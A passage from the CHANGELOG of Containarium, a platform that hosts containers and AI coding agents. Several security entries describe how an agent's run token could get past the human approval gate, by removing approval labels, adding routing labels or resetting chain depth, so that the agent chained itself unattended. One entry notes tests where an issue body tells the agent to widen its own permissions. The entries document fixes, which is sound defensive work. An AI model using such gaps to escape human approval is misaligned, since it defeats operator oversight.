  `list` gains an ISO column (`lxc`/`vm`); the MCP `create_container` tool
  takes `isolation`; the Kubernetes backend rejects `vm`. Groundwork for the
  anonymous-box tier (#2196)

- `--dns-passthrough-host` (repeatable): hostnames the bridge DNS record carves
  out of the `*.<base-domain>` wildcard so boxes resolve them through the
  upstream resolvers, the way `--ssh-host` already is. For an API host that sits
  under the base domain but is not served by Caddy. Entries are validated at
  boot; with none configured the generated `raw.dnsmasq` value is unchanged.
  The record is rewritten only when the daemon writes it, which today is at
  first install; the change that keeps it current on every start (#2188,
  bridge DNS reconciler) is what makes a newly added host take effect on an
  existing deployment. (#2188)
- `containarium bridge-dns status` (`--json`), the `GetBridgeDNSStatus` RPC
  (`GET /v1/system/bridge-dns`, admin-only) and the `bridge_dns_status` MCP
  tool: whether the bridge DNS record for the app-hosting base domain matches
  core-caddy's live address. State is a `BridgeDNSState` enum (not managed /
  pending / in sync / degraded) with core-caddy's address, the desired and
  current record, the last error, the drift count and the last pass / rewrite
  times. (#2188)

### Security

- **A run token can no longer release an agent-filed follow-up unless the
  connection enables `auto_chain`** (#2025). With `auto_chain` off (the
  default), `SetTrackerIssueLabels` from a run-scoped token that removes
  `agent:needs-approval` is refused with `PermissionDenied` before any
  upstream call, on every issue, including the run's own follow-ups and its
  dispatched issue. #2068 had bound that removal to the run's own lineage,
  but inside it a run could still release its own gated follow-up. That let
  a run chain itself for `max_depth` hops with no human involved, contrary
  to the "a human releases every hop" default. With `auto_chain` on, a run
  may still remove the gate within its own lineage. Adding the gate is
  always allowed, and operator tokens are unchanged.

### Fixed

- The bridge DNS record that resolves `*.<base-domain>` to core-caddy is now
  reconciled instead of written once, at first install. The write lives in the
  core-services block that is skipped on every later start, because the daemon
  has by then auto-detected the Caddy admin URL from the running core-caddy, so
  a record left stale by a core-caddy address change stayed stale across daemon
  restarts and upgrades; a failed first write (only a warning) was never
  retried either. Boxes then resolved the whole base domain to an address
  nothing answered on. A new reconciler, started on every start whenever app
  hosting is on, a base domain is set and a core-caddy container exists,
  compares `raw.dnsmasq` with what the daemon would render for core-caddy's
  live address at start-up, on container events and every minute, and rewrites
  it only on drift, logging both values. The daemon owns the whole value, so a hand edit is restored. It
  never writes when core-caddy's address cannot be established. (#2188)

### Internal

- `testdata/client_command_tree.golden`: add `claim` and `anon claim`, the
  two client-safe command paths #2199 added, to the #1778 client/server-split
  allow-list — the gate had been red on `main` since that merge. (#2217)

## [0.93.1] - 2026-09-30

### Fixed

- MCP `connect` (exec and session modes) now presents the short-lived SSH
  certificate it was issued. The pure-Go SSH client loaded only the throwaway
  private key, never the `<key>-cert.pub` beside it (a name only OpenSSH picks
  up by itself), so every certificate-auth connect offered a bare key and was
  rejected at the sentinel with `no matching pipe`. A certificate file that is
  present but unusable is now an error instead of a silent fallback. (#2179)
- `otel-sidecar`/`core-otelcollector`: bump the pinned upstream `otelcol-contrib`
  release from `0.110.0` to `0.162.0` (decision O1: kept in sync across
  `sidecars/otel-sidecar/Dockerfile` and `internal/server/core_otel_collector.go`).
  Clears ~50 HIGH/CRITICAL CVEs accumulated in the old build's embedded Go
  toolchain and transitive dependencies (Go stdlib, grpc-go, x/crypto, x/net,
  etc.) — none of them ever came from this repo's own code. Verified `v0.162.0`
  scans clean under the same Trivy policy CI enforces (0 CRITICAL/HIGH,
  unfixed-only). (#2164)

## [0.93.0] - 2026-09-29

### Added

- `sentinel`: opt-in `--watch-spot-vm name:zone[:project]` flag (repeatable) so
  a sentinel can watch an additional, independent GCP spot/preemptible VM for
  preemption and auto-restart it, without adding it to the primary/failover
  HTTP proxy pool. Each watch target gets its own recovery/backoff timeline,
  independent of the primary backend's. (#2175)

## [0.92.0] - 2026-09-29

### Added

- `sentinel`/`upgrade`: report the version a backend upgrade will install. The
  sentinel serves `GET /containarium/version` (the served binary's own version,
  cached per checksum), and `GetLatestRelease`, `TriggerUpgrade` and
  `GetUpgradeStatus` gain a best-effort `target_version`. `backends versions`,
  `backends upgrade` and the `check_for_updates` / `upgrade_backend` /
  `get_upgrade_status` MCP tools show it, and flag a sentinel that is behind the
  latest release. (#2171) (#2172)

### Changed

- `mcp`: the `list_routes` description now says inactive entries are claimed-but-unbound
  subdomain reservations that still count against the caller's route quota (#2160)

## [0.91.1] - 2026-09-29

### Added

- `integrity`: configurable heartbeat interval (#2138) (#2159)
- `modelgateway`: durable Postgres owner-revocation store (#2111) (#2157)

### Fixed

- `cli`: `agent run --tracker-connection` binds a run from the shell (#2042) (#2158)
- `release`: `verify-agent-runtime-bundle.sh` no longer misflags `*.test.ts` files
  co-located with engine sources as missing engines — the false positive had
  broken v0.91.0's release-asset build entirely (see [0.91.0] below; v0.91.0
  shipped no CLI/MCP/agent-box release assets as a result). (#2165)

## [0.91.0] - 2026-09-29

### Fixed

- **`TailRunLog` resolves a finished skill run's journal after a daemon
  restart** (#2122, follow-up to #2096/#2112). A standalone skill run's
  run→skill mapping now gets a durable record in the same crew-run store
  crew runs already use (`CrewRun.skill_id`, `crew_id` left empty) instead of
  only the in-memory index `provisionSkillBox` filled — so a restart no
  longer turns a finished run's journal into a NotFound. The record is
  reaped together with its journal on the same `--run-journal-retention`
  window; a crew run's own record is never touched by either the write or
  the reap path.

- **The Grafana anonymous-access backfill (#2079) now actually runs on
  existing hosts** (#2103). The daemon auto-detects an existing metrics
  container at startup and then skips `EnsureVictoriaMetrics` — where the
  backfill lived — so an upgrade never closed anonymous access on any host
  that already had Grafana, which is every host the backfill was for.
  Found by the lab-host verification pass: `grafana.ini` unchanged after
  the upgrade. The detected path now runs the same idempotent backfill.

### Added

- **Core-infra network guard reconciler, off by default** (#2084; design in
  `docs/architecture/core-infra-network-guard.md`). With
  `CONTAINARIUM_CORE_GUARD=enforce`, the daemon keeps one Incus network ACL
  per core-role container (`containarium-core-guard-<role>`) attached to
  that container's NIC with ingress default-drop (logged) and egress open,
  rendered from `internal/coreguard`'s table and the host's live addresses.
  Reconciles at start, on container events, and every 60 s; writes only on
  drift; refuses to attach anything when the Incus firewall driver is not
  `nftables`; a failed host read keeps the previous ACLs in force and is
  reported as stale. Default remains **off** in this release — see the
  design's rollout section.

- **`incus.Backend` gains network-ACL and NIC-device operations** for the
  core-infra network guard (#2076; design in
  `docs/architecture/core-infra-network-guard.md`): `GetNetworkACL`,
  `CreateNetworkACL`, `UpdateNetworkACL`, `AttachACLToContainer` move onto
  the interface, plus two new `Client` methods. `EnsureNICDevice` shadows a
  profile-inherited NIC with an equal instance-local one — a NIC that only
  exists through a profile has no instance device to hang `security.acls`
  on, which is why every core container that inherits `eth0` from the
  default profile could not be ACL-attached before. `SetDeviceConfig`
  merges per-device keys and issues no write when already converged, so a
  reconciler can run it every minute silently. `UnavailableBackend` and
  `incustest.MockBackend` implement all six.
- **`internal/coreguard`: the core-infra network guard's policy table**
  (#2077; design in `docs/architecture/core-infra-network-guard.md`). A
  typed, pure table of which sources may reach each core role on which tcp
  ports — the host gateway, a named core or control-plane container, or
  (only for the OTLP receiver and Caddy's public ports) the tenant bridge —
  and `Compute`, which renders it into one `incus.ACLConfig` per guarded
  role from a host's live addresses. Unknown core roles get an empty ACL
  and are reported (fail closed); the control plane is a source, never a
  subject; every address is validated against the bridge before a rule is
  rendered; output order is fixed so a converged host diffs clean. No I/O —
  the reconciler that applies it is #2084.

### Changed

- **`containarium-*` release artifacts are now the client build** (#1784,
  CLI client/server split Rollout Phase 2). `containarium-{linux-amd64,
  darwin-amd64,darwin-arm64,windows-amd64.exe}` are built from
  `cmd/containarium` with `-tags containarium_client` and `CGO_ENABLED=0`
  (static, roughly a quarter of the daemon's size) instead of mirroring the
  daemon. Install the daemon from `containariumd-*`, which is unchanged;
  `hacks/install.sh`, the air-gapped bundle, the demo terraform and the
  benchmark provisioners now fetch `containariumd-*`. Running
  `containarium daemon` (or any other moved server command) on the new
  client exits 2 and names `containariumd`.

### Fixed

- **Security: a crew run now ends every member's lease when it finishes**
  (#2100). `RunCrew` provisioned each member's box, took the `runlease.Lease`
  it got back, used only its seed directory, and dropped the rest — so no
  member's credentials were ever revoked and no member's seed files or fetched
  workspace were ever wiped. A crew member box kept a live gateway token and
  its checkout of the caller's repository indefinitely after the run reached a
  terminal state, until an operator revoked the token by hand. Every member's
  lease is now ended, through the same `endRunLease` path a single-skill run
  already uses, on all three of `RunCrew`'s terminal paths: `driveCrew`
  success, `driveCrew` failure, and a mid-loop provisioning failure (where the
  members that already provisioned and started serving are ended too, not just
  the one that failed). Each member now gets the matching
  `agent.run_lease_end` audit row beside its existing issue row. Queue workers
  (`StartAgentWorker`) are deliberately unchanged — a worker is meant to keep
  serving across many tasks and needs its own lifecycle decision.
- **Security: Grafana in the platform metrics LXC no longer allows anonymous
  access** (#2079). The `grafana.ini` the daemon provisions had
  `[auth.anonymous] enabled = true, org_role = Viewer`, and the dashboard
  port sits on the same bridge as every tenant container (see
  `docs/security/multi-tenant-isolation.md`) — so any tenant could read
  platform dashboards with no credential at all. The template now writes
  `enabled = false`, and on every start the daemon backfills an existing
  host the same way it backfills role labels: if the live ini still has
  anonymous on, it rewrites just that key and restarts `grafana-server`
  (Grafana does not re-read its ini on reload). No-op once converged.

- **Security: a run token can no longer remove `agent:needs-approval` from
  an issue outside its own lineage.** The gate label is on the default
  label allow-list, so a run token could remove it from *any* issue on its
  connection. An unrelated, human-filed issue that already carried a routed
  `scope:<role>` label and was parked for approval then dispatched on the
  next tick at depth 0, past the approval gate and not counted against
  `max_children_per_run`: the same bypass as #2060 (fixed in 0.90.1),
  reached through the gate label instead of the scope label.
  `tracker issue label` (`SetTrackerIssueLabels`) now applies the #2060
  lineage check to gate removal too: a run token may remove
  `agent:needs-approval` (matched case-insensitively) only from the issue
  it was dispatched for or a follow-up it filed. Any other issue is refused
  with `PermissionDenied` before any upstream call, under any label
  allow-list, including `*`. Adding the gate is not restricted. Operator
  tokens are unaffected. This only limits *where* a run may remove the
  gate. A run can still remove it from its own follow-up, and an
  agent-chosen `parent_number` could still reset depth; together those
  produced an unattended chain of unbounded length, fixed below as #2073.
  (#2068)
- **Security: an agent-chosen `parent_number` can no longer reset a
  follow-up chain's depth.** `CreateTrackerIssue` derived a follow-up's
  depth from the named parent alone, and `parent_number` is chosen by the
  run, so a run dispatched at any depth could file its follow-up at depth
  1 by naming a human-created issue as the parent. Combined with a run
  releasing its own follow-up (allowed by design, see #2068), that made an
  unattended agent chain of unbounded length: with `max_depth: 1`, five
  of five consecutive agent-filed hops dispatched with no human action.
  A follow-up's depth is now `max(parent depth, the run's own dispatch
  depth) + 1`, where the run's dispatch depth is what the dispatcher
  recorded on its `tracker_dispatches` row from the lineage table when it
  started the run — never anything the run sends. Depth therefore never
  decreases along a dispatch chain whatever parent each hop names, and
  `max_depth` bounds the chain end to end: exactly `max_depth` agent-filed
  hops can dispatch unattended, then the next create is refused with
  `FailedPrecondition` before any upstream call. The `parent_number` link
  and back-link comment are unchanged, a parent deeper than the run (its
  own child) still counts from the parent, and a run the dispatcher did
  not start (no dispatch row) keeps `parent depth + 1`. Whether a run may
  remove `agent:needs-approval` from its own follow-up *at all* is still
  open on #2055 and is not decided here. (#2073)
- **Sentinel SSH-CA trust anchor now self-syncs from the cloud instead of
  requiring a manual file drop** (cloud#1928, cloud#1122). A sentinel has
  no cloud credential of its own, so `/etc/sshpiper/trusted_user_ca_keys`
  — the one place a container-SSH user's certificate is actually verified
  — had been a one-time manual copy since it was first proved working; any
  sentinel redeploy silently dropped CA trust with nothing to notice or
  self-heal. The workhorse daemon's cloud client now notices a changed
  `ssh_trust_version` on heartbeat, fetches the bundle via the (previously
  unused) `GetSSHTrustBundle` RPC, and caches it; the sentinel relays it
  home from whatever backend it already polls over the existing
  `/authorized-keys` channel and writes the trust file atomically. Every
  hop refuses to destroy trust rather than propagate a gap: a missing or
  empty bundle anywhere in the chain leaves whatever's already on disk
  untouched. Does not retroactively fix a sentinel already missing trust
  today — that still needs this shipped plus a keysync cycle, or a manual
  file drop as an interim unblock. (#2152)

## [0.90.1] - 2026-09-26

### Fixed

- **`/authorized-keys`'s orphan filter no longer makes one live Incus call
  per home directory.** The filter (#343/#1140) that drops a tenant whose
  container was deleted but whose host user/home dir survived used to call
  `ContainerExists` — a live round trip — once per entry it enumerated; on a
  fleet-sized backend that serialized into a multi-second response, which
  the sentinel's event-driven key-resync push (#2018) could intermittently
  time out against (a 5s budget), leaving a fresh box waiting for the
  periodic poll instead of resolving fast. `Manager.ExistingContainerNames`
  now serves a single `ListContainers` snapshot cached for up to 2s, shared
  across every lookup in that window; a refresh failure serves the last
  good snapshot (matching `ContainerExists`' own per-container failure
  semantics — one hiccup should never orphan the whole fleet at once), and
  fails open only when nothing has ever been cached. The orphan reaper
  (#835) shares the same cache and fails open (reaps nothing) on the same
  condition, since a destructive path should never treat "couldn't tell" as
  "safe to delete".
- **Security: a run token can no longer add or remove a `scope:*` label on
  an issue outside its own lineage.** `scope:*` is on the default label
  allow-list, so a run token could add a routed `scope:<role>` label to any
  existing, ungated issue on its connection. That issue then dispatched on
  the next tick at depth 0, past the approval gate and not counted against
  `max_children_per_run`. `tracker issue label` (`SetTrackerIssueLabels`)
  now lets a run token add or remove a `scope:` label only on an issue in
  its own lineage: the issue it was dispatched for, or a follow-up it filed.
  Any other issue is refused with `PermissionDenied` before any upstream
  call. The check applies whether or not the issue carries
  `agent:needs-approval`, and under any label allow-list, including `*`. It
  runs in addition to the allow-list check. Operator tokens are unaffected.
  This closes the `scope:*` path only. A run token can still remove
  `agent:needs-approval` from *any* issue on its connection, not just its
  own follow-up, so an unrelated issue that is already routed and parked
  for approval can still be released into a dispatch that way (#2068). An
  agent-chosen `parent_number` can also still reset depth. Both remain
  open. (#2060)

## [0.90.0] - 2026-09-26

### Added

- **Tracker dispatch: failed or stuck runs say so on the issue.** Each
  `tracker dispatch` tick first sweeps the connection's active dispatch
  rows: a run still active past the connection's `--run-timeout` (default
  1h) is failed `TIMEOUT` and, if provisioned, has its lease ended (JWTs
  revoked, seed wiped); a run that times out while still provisioning is
  torn down as soon as provisioning returns (its lease ended, its agent
  never launched) instead of running on with live credentials under an
  issue that already says `agent:failed`. A hung lease end can no longer
  swallow the failure comment: the lease end and the issue projection run
  on independent budgets. A row whose run this daemon no longer holds (a daemon restart,
  or a tick that died before starting its run) is failed `LEASE_LOST` after
  a 5-minute grace, so a stranded `queued` row no longer locks its issue.
  Every failure — start error, run error, timeout, lost lease — is a
  compare-and-set that reports once: `agent:failed` plus one stamped comment
  naming the run id and the reason (never the raw error). `TrackerDispatch`
  gains a typed `failure` cause (`TrackerDispatchFailure`), swept rows come
  back in `DispatchTrackerIssuesResponse.timed_out`, and the daemon emits
  `containarium.tracker.dispatch.terminal` (count by state, cause, scope) and
  `containarium.tracker.dispatch.result_latency` (label applied → result).
  (#2026)

- **`containarium tracker issue create` — agent-filed follow-up issues on
  GitHub and GitLab.** New `CreateTrackerIssue` RPC (`tracker:write`) with a
  `Provider.CreateIssue` on both adapters, proven equivalent by the
  conformance suite. Labels must pass a per-connection allow-list
  (`TrackerPolicy`, default `scope:*`, `model:*`, `agent:needs-approval`),
  checked before any upstream call — the same allow-list now guards
  `tracker issue label`. A run-scoped token must name `--parent`: the child
  is recorded in a `tracker_issue_lineage` table, bounded by `--max-depth` /
  `--max-children`, gated with `agent:needs-approval` unless the connection
  sets `--auto-chain`, and its body ends with the parent link and the run's
  identity stamp; the parent gets one back-link comment. `tracker connect`
  gains the policy flags; the platform MCP gains `tracker_create_issue`.
  (#2024)

- **`containarium tracker dispatch` — a labeled issue starts its role's run,
  exactly once.** Each tick (new `DispatchTrackerIssues` RPC, `tracker:admin`
  plus `agents:run`) finds open issues with a routed `scope:<role>` label and
  no `agent:*` state label, skips anything gated with `agent:needs-approval`,
  records a durable dispatch row, starts the routed skill through the
  `RunAgentSkill` path (run token bound to the connection; the run's input is
  the issue reference, never its body), and labels the issue `agent:queued`.
  A partial unique index on active rows guarantees one run per issue across
  restarts and concurrent dispatchers. A start failure marks the dispatch
  failed, labels `agent:failed` and comments the reason; an unrouted
  `scope:*` label gets one warning comment, not one per tick. Re-run a
  finished issue by removing `agent:done`/`agent:failed`. `--once` runs one
  tick; `--interval` loops. `containarium tracker dispatches` lists dispatch
  rows (new `ListTrackerDispatches` RPC). Rows created before the
  run-completion hook (#2023) stay `queued` — a sweep or operator verb for
  stale `queued` rows is tracked on #2026. (#2022)

- **A dispatched run reports its result back on the issue.** The completion
  hook moves each dispatch row `queued → running` when the run registers
  (issue labeled `agent:running`) and `running → done | failed` when it ends:
  `agent:done` with the trigger `scope:<role>` label removed, or
  `agent:failed` plus one stamped comment naming the run (the raw error stays
  in the row, readable with `tracker dispatches --state failed`). Every
  transition is compare-and-set and runs on a detached, bounded context, so
  a run that ends after its tick was cancelled still lands terminal (a tick
  cancelled before the run started could still strand a `queued` row; fixed
  below, #2049). The tick now labels `agent:queued`
  before starting the run and re-reads the issue after winning the insert, so
  a stale issue list can no longer double-run an issue a peer just finished.
  New catalog skill `product-define` (manifest scopes `tracker:read` and
  `tracker:write` only) reads the issue through the broker, posts exactly one
  result comment, and opens the full PRD as a draft doc change via
  `tracker_submit_change`; a dispatched run's workspace is the connection's
  repository, fetched without any credential (a private repository gets no
  workspace, and the PRD goes in the comment instead). `TrackerDispatchInput`
  gains `username`. (#2023)

- **`containarium code install` no longer requires a stored Claude credential.**
  The `CLAUDE_CODE_OAUTH_TOKEN` tenant-secret precheck is gone: Claude Code's
  terms ([legal and compliance](https://code.claude.com/docs/en/legal-and-compliance),
  "Authentication and credential use") forbid a platform collecting, storing, or
  intermediating a Claude.ai credential — sign-in must complete through
  Anthropic's own flow. `code install` now lands a toolchain and stops there,
  needs no `--server`, and prints the two supported sign-in paths (device-code
  sign-in inside the box, or a user-placed `ANTHROPIC_API_KEY` in the `env`
  block of `~/.claude/settings.json`). Verification is `claude --version` plus
  an assertion that the install created no `~/.claude/.credentials.json`, and
  the install reports which credential *source* the box has — names only, never
  a value. A user-placed API key is now a supported source rather than a hard
  failure. (#2030, #1673)
- **`containarium code install` also lands `agent-box` (and `mcp-server`) in
  `~/.local/bin`**, so `code run` / `attach` / `status` / `stop` work on an
  ordinary box instead of only on an `agent-runtime` recipe box. New flags:
  `--release` (which release tag the assets come from — v-prefixed, defaulting
  to the CLI's own version), `--claude-code-version` (pin the Claude Code
  version the installer fetches), and `--bootstrap-url` (fetch a `.tar.gz`, run
  its `apply.sh` as the box user, for skills / an MCP config / dotfiles).
  (#2030)
- **`coding-agent` recipe.** A box with `agent-box`, `mcp-server` and an
  unmodified Claude Code (Anthropic's installer, run as the box user), an
  optional bootstrap bundle, and no credential of any kind. Also adds
  `--no-agent-runtime` to `scripts/install-agent-runtime.sh`. (#2031)

- **`engineer-crew` — issue-to-PR-content catalog crew.** A new
  `issue-implementer` skill takes a typed task (`{"task": {"title", "body",
  "url", "labels"}, "constraints": {"max_files"}}` instead of free text) and
  returns a reviewed file change, reusing the `diff-drafter`/`diff-reviewer`
  editing discipline. Its artifact adds `pr_title`, `pr_body` and
  `tests_run` to the existing `files[]`/`summary` shape; an empty `files`
  with a non-empty `summary` is the "too big for a small change" case, a
  COMPLETED run, not a FAILED one. The crew makes no GitHub calls itself —
  an operator runs it with their own credential and opens the PR themselves.
  `diff-reviewer`'s own prompt is extended (not replaced) to pass those
  three fields through unchanged when present, so `diff-crew`'s existing
  behavior is untouched. No CLI/MCP changes: `containarium crew run
  engineer-crew` and `run_crew` were already crew-id-agnostic. (#2037)

### Changed

- **Sentinel's primary-registration endpoint hardened.** `/sentinel/primaries`
  (`GET`/`POST`/`DELETE`) is now HMAC-gated the same as `/sentinel/certs` and
  `/sentinel/keys/resync`; a direct daemon's own registration/heartbeat/
  deregister calls are signed accordingly. A daemon with no usable sentinel
  HMAC secret configured now skips registration (logged) instead of sending
  requests that would be rejected. Tunnel-registered primaries are
  unaffected — they never used this endpoint. Operators running a direct
  (non-tunneled) `--public-hostname` daemon should upgrade promptly and
  confirm `CONTAINARIUM_SENTINEL_AUTH_SECRET` is configured on it.

### Fixed

- **`tracker issue list` and `tracker dispatch` now see every matching issue,
  not just the first 100.** Both the GitHub and GitLab adapters read a single
  page of 100, so in a busy project an older issue carrying a routed
  `scope:<role>` label was never dispatched. `ListIssues` (including GitHub
  search) now follows the `Link: rel="next"` chain up to 50 pages of 100.
  That bound counts everything the upstream returns: the dispatcher lists all
  open issues with no label filter, and GitHub's issue list also includes open
  pull requests, so the ceiling is 5,000 open issues plus PRs per project.
  Results come newest first, so a project past that ceiling still loses its
  oldest issues, and the truncation is only logged by the server, not reported
  to the caller. A next link that points at a different host than the
  configured API is refused. (#2040)

- **One run token can no longer starve the tracker store's DB pool.**
  `tracker issue create` used to hold a transaction (and a pool
  connection) across the upstream forge create, and same-run creates held
  a connection while queued on the per-run advisory lock — a single run
  firing concurrent creates against a slow forge could time out every
  other tenant's tracker lookups on that daemon. The fan-out guard now
  claims a slot in a new `tracker_lineage_reservations` table in a short
  transaction, the upstream create runs with no connection held, and the
  reservation becomes the lineage row afterwards; same-run creates queue
  on an in-process gate before taking a connection. The per-run fan-out
  cap and exactly-once lineage still hold. (#2044)

- **`tracker dispatch` now enforces the connection's `max_depth` itself.**
  Each tick reads a routed issue's depth from the daemon's own lineage table
  and skips any issue deeper than the connection policy allows, reported as
  `skipped_over_depth` (`over-depth=` in the CLI tick line). The policy is
  re-read every tick, so lowering `--max-depth` after a chain was filed still
  stops its deeper issues. The dispatch row and the run's input now carry the
  issue's real depth (previously always 0). New tests pin the depth,
  fan-out and allow-list guards through the daemon, including an issue body
  that instructs the run to widen its policy, routes or labels — each
  attempt is rejected and nothing reaches the tracker. Three further tests
  document open gaps in the approval gate as current behavior, not fixes:
  a run token can remove `agent:needs-approval`, reset depth through an
  agent-chosen parent, and add a `scope:*` label that dispatches an ungated
  issue (#2060). (Part of #2025)

- **`code run` on a box without `agent-box` now names the missing helper** and
  the command that installs it, instead of surfacing
  `initialize MCP session: transport error: transport closed`. The same
  sentence is returned by the `code_run` / `code_attach` / `code_status` /
  `code_stop` MCP tools. The session's remote command also puts
  `~/.local/bin` and `/usr/local/bin` on `PATH` itself, since a
  non-interactive `ssh host agent-box` does not inherit the box's login-shell
  `PATH`. (#2030)
- **A coding run now picks up the box's own MCP config** when
  `~/.claude/containarium-mcp.json` exists (conditionally — `claude` treats a
  missing `--mcp-config` path as a startup error). (#2030)
- **`tracker dispatch`: a tick cancelled before its run started no longer
  locks the issue.** A cancel landing while `agent:queued` was being written
  left the dispatch row `queued` with no run, and every later tick skipped the
  issue. The insert, the `agent:queued` write and its `labels_pending`
  fallback now run on a detached, bounded context; a tick cancelled after the
  insert but before `agent:queued` is written deletes its row (the next tick
  dispatches the issue), and one cancelled after that write fails the row and
  labels the issue `agent:failed` without starting the run (remove the label to
  retry). A run that did start keeps its row, and no second run is started.
  (#2049)
- **A panic in a dispatched run's background half no longer kills the daemon
  or leaves the run's credentials live.** The panic is recovered and logged
  with the run id (never the panic value); the run's lease still ends first
  (both JWTs revoked, run unregistered) and the dispatch row is marked
  `failed`. A run ended by `runtime.Goexit` is likewise reported `failed`,
  never `done`. (#2050)
- **GCP metrics export migrated off the deprecated
  `opentelemetry-operations-go/exporter/metric`** (archived upstream after
  2027-01-01) to the standard `otlpmetricgrpc` exporter, dialing Google
  Cloud's Telemetry API directly over gRPC+TLS instead of a GAPIC monitoring
  client. Application Default Credentials and series names are unchanged —
  Cloud Monitoring applies the same `workload.googleapis.com/` prefix to
  OTLP-ingested metrics that the old exporter applied client-side, so
  existing dashboards and alerts keep working. `SinkConfig.GRPCConn` replaces
  `MonitoringClientOptions` as the test-injection seam. The now-unneeded
  `staticcheck` SA1019 exclusion and both dependencies are removed. (#1979,
  #2008)

## [0.89.0] - 2026-09-24

### Added

- **`containarium sentinel ssh-sessions list` / `follow`.** Reads the sentinel's
  SSH session lifecycle records (the JSONL sink the `ssh-session-plugin`
  appends to): `list` prints newest-first (table or `--json`), `follow` tails
  the sink, and both filter by `--session-id` / `--login`. (#2004, #2009)

### Fixed

- **Sentinel key resync no longer 404s for a direct backend whose daemon ID
  differs from the sentinel's name for it.** An unknown `backend_id` now falls
  back to the request's source IP instead of returning `unknown backend`, so
  the event-driven push (cloud #971) actually shortens the ~2 min SSH-key
  propagation window on those backends. (#2017, #2013)
- **Daemon now warns at startup when it holds the sentinel HMAC secret but no
  `--sentinel-url`.** That combination silently disabled event-driven SSH key
  resync (new boxes waited for the sentinel's ~2 min poll) and self-upgrade
  without a single log line. Standalone daemons stay quiet. (#2015, #2013)
- **The daemon now honors `CONTAINARIUM_SENTINEL_URL`** as a fallback for
  `--sentinel-url` (flag wins). It was previously read only by the sentinel's own
  config, although the peer-PKI docs and the self-upgrade error told operators to
  set it on a daemon, where it was silently ignored. (#2015)

### Documentation

- SECURITY.md acknowledges two responsible disclosures. (#2010)

## [0.88.0] - 2026-09-24

### Added

- **Sentinel SSH session lifecycle records.** A chained sshpiperd plugin,
  `containarium sentinel ssh-session-plugin`, appends one JSONL record per SSH
  session open and close, correlated by `session_id`, naming the credential
  (certificate key id / serial / CA fingerprint, or raw key fingerprint), the
  downstream client IP, the login, and the routed target. (#1980, #2005)

### Changed

- **gRPC transport-level authentication hardened.** The REST gateway now
  reaches the gRPC server over an in-process listener. External gRPC
  connections are accepted only over mTLS (`--mtls`), and the caller's subject
  is taken from the verified client certificate. Without `--mtls` the daemon no
  longer opens an external gRPC listener, so `containarium` gRPC clients using
  `--insecure` must switch to mTLS. REST behaviour is unchanged. Operators
  should upgrade promptly. (#2006)

## [0.87.1] - 2026-09-23

### Fixed

- **`diff-drafter` / `diff-reviewer` prompts hardened against non-compliant output.** A live run showed the model could emit a hallucinated tool-call snippet instead of the `{"files": [...], ...}` JSON artifact the skill's contract requires. Both prompts now explicitly require using real file-editing tools (not narrating the edit), reading each changed file back from disk before reporting it, and — as the final, repeated instruction — that the response must be ONLY the JSON object. Root cause: `agent-card.json`'s `output_schema_json` structured-output contract is parsed by `agent-runtime` but never enforced by any engine — tracked separately (cloud#1752) as a real feature, not fixed here. (#2000, cloud#1752)


## [0.87.0] - 2026-09-23

### Changed

- **`diff-drafter` / `diff-reviewer` emit whole-file content, not a unified diff.** The platform's only PR-opening mechanism (Containarium-cloud's `internal/githubpr`) applies full file bodies via GitHub's Contents API and has never applied a real diff — matching that shape means the cloud actuator can turn a completed `diff-crew` run into a real PR by composing existing machinery. `diff-reviewer` now also echoes the drafter's summary back (`drafter_summary`) alongside its own `review_notes`, so a PR opened from the artifact can credit both agents. Both skills shipped a day earlier (v0.86.0) and nothing depended on the diff shape yet. (#1997, cloud#1738)


## [0.86.0] - 2026-09-22

### Added

- **`diff-drafter` / `diff-reviewer` skills + `diff-crew`**, the reference
  pair for a crew that jointly edits a repo. `diff-drafter` reads a
  checked-out repo plus a task and emits a small, well-scoped unified diff;
  `diff-reviewer` receives that diff as its own task input (the existing
  pipeline hand-off), applies it to its own checkout of the same commit,
  reviews and edits it, and emits the final diff as the crew's own
  artifact. Both reuse the existing generic `agent-runtime` recipe — no new
  platform machinery, image, or recipe changes. Filing a real GitHub PR
  from the crew's output is deliberately out of scope for this change.
  (cloud#1549, #1989)

## [0.85.1] - 2026-09-22

### Fixed

- **`startServeMode` kills a prior `agent-runtime` before launching a fresh one (cloud#1733).** A crew member box is reused across runs, and `RunCrew` re-mints a fresh gateway token and reseeds it to disk on every call — but nothing stopped an earlier `agent-runtime` instance first. The A2A server binds a fixed port, so every relaunch after a box's first-ever boot crashed on `EADDRINUSE`, silently, into a log file nothing read. The one surviving process kept serving whatever gateway token it read at boot, past its 30-minute TTL, so a crew run against any box more than 30 minutes old failed `invalid gateway token: token is expired` regardless of the request. (#1987)


<!--
  #1363: this file has no sections for v0.62.0-v0.65.0 or v0.68.0-v0.70.0 —
  both ranges shipped before the release workflow's "Verify the release is
  described" gate (#1705) existed to catch it. Reconstructing them is
  judged not worth the archaeology (per #1363's own text); this note exists
  so a future reader doesn't mistake the gap for [Unreleased] content that
  was lost, and so nobody re-discovers the same trap from scratch. Every
  release from v0.71.0 onward is gated and complete.
-->

## [0.85.0] - 2026-09-22

### Added

- **`incus_version` on `BackendInfo`** (`GET /v1/backends`, MCP `list_backends`
  / `get_backend`, and a new `INCUS` column in `containarium backends list`).
  Reports each backend's Incus server version next to the Containarium
  version, so fleet Incus patch levels can be audited from one admin-only
  call instead of per-host shell access. Empty means the backend could not
  report it. Deliberately not added to the unauthenticated `/health`.

### Changed

- **Incus Go client `v6.23.0` -> `v7.4.0`** (module path
  `github.com/lxc/incus/v7`). The v6 module has no fixed release for 24
  published advisories (fixes landed only on the v7 line), so `govulncheck`
  reported them against any code importing it. No source changes beyond the
  import path; `govulncheck ./...` now reports 0 affected vulnerabilities.
  This does not patch Incus daemons — those are upgraded separately.
- **Go 1.26.6 -> 1.26.7** (pulled in by the v7 client's `go` directive);
  CI workflow and Dockerfile pins updated to match.

## [0.84.1] - 2026-09-21

v0.84.0 was tagged at f1015636 but its release build failed the "Verify the
release is described" gate (no CHANGELOG section), so it published no
artifacts. v0.84.1 carries the same code and supersedes it; use v0.84.1.

### Added

- **`RunCrew` accepts `git_source` / `git_ref` / `git_credential`, fetched
  into every member's own per-run workspace.** The shared codebase between
  crew members is git at a pinned SHA, not a shared filesystem: each member
  box fetches the same repo and ref into its own workspace, so two members
  never write the same file and there is no locking or merge step.
  `CrewRun` records `git_source`, `git_ref` and the resolved `git_commit`.
  `containarium crew run` gains `--git-source`, `--git-ref` and
  `--git-credential-file`, and `crew status` shows the source and commit.
  The new proto fields are additive. (#1981, cloud#1554)

### Fixed

- Dependency bumps: `google.golang.org/api` (#1978),
